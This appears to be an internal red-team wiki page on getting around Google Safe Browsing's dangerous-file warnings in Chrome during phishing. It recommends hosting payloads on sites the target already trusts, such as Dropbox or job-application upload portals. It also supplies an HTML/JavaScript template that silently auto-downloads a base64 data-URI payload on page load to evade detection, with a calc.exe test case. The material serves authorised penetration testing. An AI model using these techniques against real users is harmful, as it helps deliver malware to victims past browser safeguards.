# Google Safe Browsing

- [Overview](#GoogleSafeBrowsing-Overview)
- [Dangerous File Type Detection](#GoogleSafeBrowsing-DangerousFileTypeDetection)
  - [Behaviour](#GoogleSafeBrowsing-Behaviour)
  - [Phishing Strategies](#GoogleSafeBrowsing-PhishingStrategies)
  - [Evading Safe Browsing](#GoogleSafeBrowsing-EvadingSafeBrowsing)
    - [Examples](#GoogleSafeBrowsing-Examples)
    - [Internal Tools](#GoogleSafeBrowsing-InternalTools)

# Overview

Google Safe Browsing is used by web browsers such as Google Chrome to check the safety of URLs and downloaded files before they are opened. These checks include both reputation checks as well as checking if the file type being downloaded is potentially dangerous. Further general information is available in the official documentation:

- [Google Safe Browsing](https://safebrowsing.google.com/)
- [Google Support - Prevent users from downloading harmful files](https://support.google.com/chrome/a/answer/7579271?hl=en)

# Dangerous File Type Detection

## Behaviour

When a potentially dangerous file type is downloaded (e.g. HTA) then Google Safe Browsing will alert the user and ask them if they want to keep it. The user will have to click through a dialog and confirm they wish to keep the file before it can be opened. This is a hindrance when phishing as it is effective in dissuading a user from opening a payload. However Google Safe Browsing doesn't show this dialog is a "user gesture" is present. This behaviour is described as per [Behavior of Download File Types in Chrome](https://chromium.googlesource.com/chromium/src/+/master/chrome/browser/resources/safe_browsing/README.md):

```
ALLOW_ON_USER_GESTURE: Potentially dangerous, but is likely harmless if the user is familiar with host and if the download was intentional. Chrome doesn't warn the user if both of the following conditions are true:

There is a user gesture associated with the network request that initiated the download.
There is a recorded visit to the referring origin that's older than the most recent midnight. This is taken to imply that the user has a history of visiting the site.
In addition, Chrome skips the warning if the download was explicit (i.e. the user selected “Save link as ...” from the context menu), or if the navigation that resulted in the download was initiated using the Omnibox.
```

A list of file extensions that result in ALLOW\_ON\_USER\_GESTURE can be identified by reading [download\_file\_types.asciipb](https://github.com/chromium/chromium/blob/master/chrome/browser/resources/safe_browsing/download_file_types.asciipb).

## Phishing Strategies

The easiest way to bypass the dangerous file type detection is to host your payload on website that the target has visited previously ("There is a recorded visit to the referring origin that's older than the most recent midnight"). If you can host your payload on a known good website then the target will probably be able to open your file directly from the browser. For example, if the target has previously visited [dropbox.com](http://dropbox.com) then they won't encounter any warning messages when opening an EXE that is also hosted on [dropbox.com](http://dropbox.com):

![](c0eefcdb431b022154d7782b0c758627cc42ef582ecf537cd4538bd9298c99d9)

Examples of possible places that targets may have visited before include:

- Well known file sharing websites that allow you to create public sharing link (e.g. DropBox, OneDrive)
- Internal or third party web applications accessed by the target that allow files to be uploaded (e.g. resumes uploaded to job application systems)

## Evading Safe Browsing

It is possible to evade Safe Browsing by storing the payloads in the data URI. This can be combined with using some JavaScript code to invoke automatic download of payloads when a targeted victim visits the web page hosting the scripted code.

The following code snippet demonstrates a simple HTML template, that automatically downloads user-supplied payload as "payload.zip" upon page load:

```
<html>
<body>
JavaScript File Download Example
<script>
var el = document.createElement("a");
el.setAttribute("href", "data:application/zip;base64,$_BASE64_ENCODE_YOUR_PAYLOAD_AND_PASTE_IN_HERE");
el.setAttribute("download", "payload.zip");
el.style.display = "none";
document.body.appendChild(el);
el.click();
document.body.removeChild(el);
</script>
</body>
</html>
```

### Examples

**Payload:** Archive file (.zip) containing a lnk file that executes calc.exe

**Tested Google Chrome browser version:** v81.0.4044.138

The following screenshot demonstrates an example where the payload is downloaded straight from a test web server:

![](165e3f2d4c00c596513415bd4837a4ae66e07489769f760db44369100baf4830)

In contrast, the following screenshot demonstrates an example where the payload is downloaded from the data URI:

![](5b192e309e211b95b0dedb8f91907b1bc0ef106e96b8c4fa1db913bf545a0207)

### Internal Tools

- GUERRILLA RADIO has a html.javascript\_download module which implements the data URI bypass shown above.